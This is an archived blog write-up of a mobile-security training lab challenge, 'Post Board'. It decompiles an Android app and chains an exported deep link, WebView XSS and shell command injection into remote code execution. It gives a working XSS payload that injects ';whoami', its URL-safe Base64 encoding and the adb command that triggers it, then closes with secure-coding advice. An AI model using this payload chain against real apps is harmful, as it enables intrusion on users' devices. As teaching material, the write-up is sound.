# Post Board Writeup — MobileHackingLab

- **Source URL:** https://mohammadibnibrahim.medium.com/post-board-writeup-mobilehackinglab-ce045b6db36c?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20260406070530/https://mohammadibnibrahim.medium.com/post-board-writeup-mobilehackinglab-ce045b6db36c
- **Fetched:** 2026-12-19
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/12400 (id 12400)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Post Board Writeup — MobileHackingLab

## بسم الله الرحمن الرحيم

Hello everyone, in this article, I will be sharing my solution for the Post Board challenge from MobileHackingLab. This challenge was a great demonstration of how improper handling of deep links combined with insecure command execution can lead to Remote Code Execution (RCE) in Android applications.

## Initial Exploration

After installing the app, I was greeted with a simple message board interface where you can post and view messages rendered as markdown. Pretty straightforward UI, nothing too fancy. But as we know, the real fun is always under the hood.

I started by decompiling the APK using `jadx` (*you can also use apktool if you prefer*) to take a look at the `AndroidManifest.xml` and see what components are exposed.

## Analyzing the AndroidManifest.xml

Right away, something caught my eye. The `MainActivity` is marked with `android:exported=”true”`:

```
<activity android:exported="true" android:name="com.mobilehackinglab.postboard.MainActivity">
    <intent-filter>
        <action android:name="android.intent.action.MAIN"/>
        <category android:name="android.intent.category.LAUNCHER"/>
    </intent-filter>
    <intent-filter>
        <action android:name="android.intent.action.VIEW"/>
        <category android:name="android.intent.category.DEFAULT"/>
        <category android:name="android.intent.category.BROWSABLE"/>
        <data android:host="postmessage" android:scheme="postboard"/>
    </intent-filter>
</activity>
```
Two things stand out here:

- The activity is exported, so other apps can invoke it.
- There is a deep link defined: `postboard://postmessage`

So we can trigger this activity externally and pass data to it. The next question is: what happens to our data once it gets there?

## Source Code Review

### The handleIntent() Function

I dug into `MainActivity` to see how it handles incoming intents. The `handleIntent()` function does all the heavy lifting:

```
private final void handleIntent() {
    Intent intent = getIntent();
    String action = intent.getAction();
    Uri data = intent.getData();
    
    if (!Intrinsics.areEqual("android.intent.action.VIEW", action) || data == null 
            || !Intrinsics.areEqual(data.getScheme(), "postboard") 
            || !Intrinsics.areEqual(data.getHost(), "postmessage")) {
        return;
    }
    
    try {
        String path = data.getPath();
        byte[] bArrDecode = Base64.decode(path != null ? StringsKt.drop(path, 1) : null, 8);
        String message = StringsKt.replace$default(
            new String(bArrDecode, Charsets.UTF_8), "'", "\\'", false, 4, (Object) null);
        
        this.binding.webView.loadUrl(
            "javascript:WebAppInterface.postMarkdownMessage('" + message + "')");
    } catch (Exception e) {
        this.binding.webView.loadUrl(
            "javascript:WebAppInterface.postCowsayMessage('" + e.getMessage() + "')");
    }
}
```
Breaking this down:

1\. It checks if the intent action is `android.intent.action.VIEW`.

2. It verifies the URI scheme is `postboard` and the host is `postmessage`.

3. It grabs the path segment (*everything after* *postboard://postmessage/*`/`.

4. It Base64 decodes the path using flag `8` which is `Base64.URL_SAFE`.

5. It escapes single quotes by replacing `’` with `\’`.

6. It calls `WebAppInterface.postMarkdownMessage()` via JavaScript.

7. If anything goes wrong, it calls `WebAppInterface.postCowsayMessage()` with the error message instead.

So our message gets passed to one of two JavaScript interface methods. Let’s see what those do.

### The `WebAppInterface`

The `WebAppInterface` class is exposed to JavaScript and has four methods annotated with [@JavascriptInterface](http://twitter.com/JavascriptInterface)

````
public final class WebAppInterface {
    private final WebAppCache cache = new WebAppCache();
    @JavascriptInterface
    public final String getMessages() {
        List messages = this.cache.getMessages();
        String string = new JSONArray((Collection) messages).toString();
        return string;
    }
    @JavascriptInterface
    public final void clearCache() {
        this.cache.clearCache();
    }
    @JavascriptInterface
    public final void postMarkdownMessage(String markdownMessage) {
        // Converts markdown to HTML using regex replacements
        String html = new Regex("```(.*?)```", RegexOption.DOT_MATCHES_ALL)
            .replace(markdownMessage, "<pre><code>$1</code></pre>");
        // ... more markdown parsing ...
        this.cache.addMessage(html);
    }
    @JavascriptInterface
    public final void postCowsayMessage(String cowsayMessage) 
            throws InterruptedException, IOException {
        String asciiArt = CowsayUtil.INSTANCE.runCowsay(cowsayMessage);
        // HTML encode the output
        String html = StringsKt.replace$default(asciiArt, "&", "&", ...);
        // ... more replacements ...
        this.cache.addMessage("<pre>" + html + "</pre>");
    }
}
````
The `postCowsayMessage` function is interesting because it calls `CowsayUtil.INSTANCE.runCowsay()`. That name sounds like it might execute something.

### The `CowsayUtil, We Found It!`

And there it is. Looking at `CowsayUtil`, I found what I was looking for. The `runCowsay()` function straight up executes a shell command:

```
public final class CowsayUtil {
    public static final Companion INSTANCE = new Companion(null);
    private static final String SCRIPT_NAME = "cowsay.sh";
    private static String scriptPath;
    public static final class Companion {
        public final void initialize(Context context) throws IOException {
            File file = new File(context.getFilesDir(), CowsayUtil.SCRIPT_NAME);
            // Copy cowsay.sh from assets to app files directory
            InputStream inputStream = context.getAssets().open(CowsayUtil.SCRIPT_NAME);
            FileOutputStream outputStream = new FileOutputStream(file);
            ByteStreamsKt.copyTo$default(inputStream, outputStream, 0, 2, null);
            file.setExecutable(true);
            CowsayUtil.scriptPath = file.getAbsolutePath();
        }
        public final String runCowsay(String message) 
                throws InterruptedException, IOException {
            try {
                String[] command = {"/bin/sh", "-c", 
                    CowsayUtil.scriptPath + ' ' + message};
                Process process = Runtime.getRuntime().exec(command);
                
                StringBuilder output = new StringBuilder();
                BufferedReader reader = new BufferedReader(
                    new InputStreamReader(process.getInputStream(), Charsets.UTF_8));
                
                while (true) {
                    String line = reader.readLine();
                    if (line == null) break;
                    output.append(line).append("\n");
                }
                
                process.waitFor();
                return output.toString();
            } catch (Exception e) {
                e.printStackTrace();
                return "cowsay: " + e.getMessage();
            }
        }
    }
}
```
Here is the problem. The `runCowsay` function just concatenates our message directly into a shell command:

```
String[] command = {"/bin/sh", "-c", CowsayUtil.scriptPath + ' ' + message};
Runtime.getRuntime().exec(command);
```
No sanitization, no escaping, nothing. Our input goes straight to `/bin/sh -c`. A simple command injection.

## Understanding the Attack Vector

Now I needed to figure out how to actually reach that vulnerable `postCowsayMessage()` function. Looking back at `handleIntent()`, our data normally goes to `postMarkdownMessage()`, not `postCowsayMessage()`.

But here is the key insight: the WebView has Javascript enabled, and `postMarkdownMessage()` converts our markdown input to HTML which gets rendered in the WebView. If we can inject JavaScript through the markdown parser, we can call `postCowsayMessage()` directly from the client side.

## Crafting the Exploit

### The XSS Payload

We can craft an XSS payload. When the image fails to load (*because x is not a valid URL*), the `onerror` handler fires and calls `postCowsayMessage()` with our command injection payload (*We were able to call a Java method through Javascript through the JavascriptInterface*):

`<img src=x onerror=WebAppInterface.postCowsayMessage("testing;whoami")>`
This calls `postCowsayMessage()` which then passes our string to `CowsayUtil.runCowsay()`, resulting in:

`/bin/sh -c "/data/data/com.mobilehackinglab.postboard/files/cowsay.sh testing;whoami"`
The `;` breaks out of the cowsay command and executes `whoami`.

### Base64 Encoding

Remember that the deep link path needs to be **URL-Safe Base64** encoded. Android’s `Base64.URL_SAFE` uses `-` and `_` instead of the standard `+` and `/`.

To encode our payload:

`echo -n '<img src=x onerror=WebAppInterface.postCowsayMessage("testing;whoami")>' | base64 | tr '+/' '-_'`
*or we can just use CyberChef.*

**Result:** `PGltZyBzcmM9eCBvbmVycm9yPVdlYkFwcEludGVyZmFjZS5wb3N0Q293c2F5TWVzc2FnZSgidGVzdGluZzt3aG9hbWkiKT4`

### Triggering the Deep Link

Now we just fire it off with ADB:

```
adb shell am start -n "com.mobilehackinglab.postboard/.MainActivity" \
    -a "android.intent.action.VIEW" \
    -d "postboard://postmessage/PGltZyBzcmM9eCBvbmVycm9yPVdlYkFwcEludGVyZmFjZS5wb3N0Q293c2F5TWVzc2FnZSgidGVzdGluZzt3aG9hbWkiKT4"
```
**Note:** We need to run the command twice to refresh the app without losing our chat.


## Solution Summary

Here is the exploitation path in a nutshell:

1. Check `AndroidManifest.xml`, find the exported activity and deep link scheme (`postboard://postmessage`).
2. Decompile the APK and trace how `handleIntent()` processes deep link data.
3. Notice that the app Base64 decodes (*URL\_SAFE*) the path and passes it to `postMarkdownMessage()` which renders markdown as HTML in a WebView with JavaScript enabled.
4. Find that `postCowsayMessage()` calls `CowsayUtil.runCowsay()` which runs a shell command with unsanitized input.
5. Craft an XSS payload using `<img src=x onerror=…>` to call `postCowsayMessage()` with a command injection payload.
6. Encode it in **URL-Safe Base64**.
7. Trigger via ADB and get RCE.

## Key Takeaways

### The Vulnerability Chain

This challenge is a textbook example of how small mistakes chain together:

1\. **Exported Component:** The activity is exported, so anyone can invoke it.

2. **Insecure Deep Link Handling:** User data from the deep link flows right into app logic.

3. **XSS in WebView:** The markdown parser does not sanitize image URLs, allowing JavaScript injection via `onerror`.

4. **Command Injection:** `CowsayUtil.runCowsay()` passes our input straight to `Runtime.exec()` with shell interpretation.

### Why URL-Safe Base64 Matters

This one got me at first. When dealing with Base64 in Android, always check which variant the app expects. `Base64.URL_SAFE` (*flag value 8*) uses:

- `-` instead of `+`

- `_` instead of `/`

If you use standard Base64, your payload will fail to decode.

### Secure Coding Practices

To avoid this kind of vulnerability:

1. **Never pass user input to shell commands:** Use parameterized execution or avoid shell entirely.
2. **Validate and sanitize all input:** Never trust data from intents.
3. **Minimize exported components:** Only export what you absolutely need.
4. **Use ProcessBuilder instead of Runtime.exec() with shell:** Avoid the `/bin/sh -c` pattern.

- ProcessBuilder is safer because it **passes arguments directly to the executable** without invoking a shell interpreter.
- `String[] cmd = {“/bin/sh”, “-c”, “cowsay.sh “ + userInput};` → Unsafe, because it passes user input directly into a shell.
- `ProcessBuilder pb = new ProcessBuilder(“cowsay.sh”, userInput);` → Safe, because it passes user input into the executable.
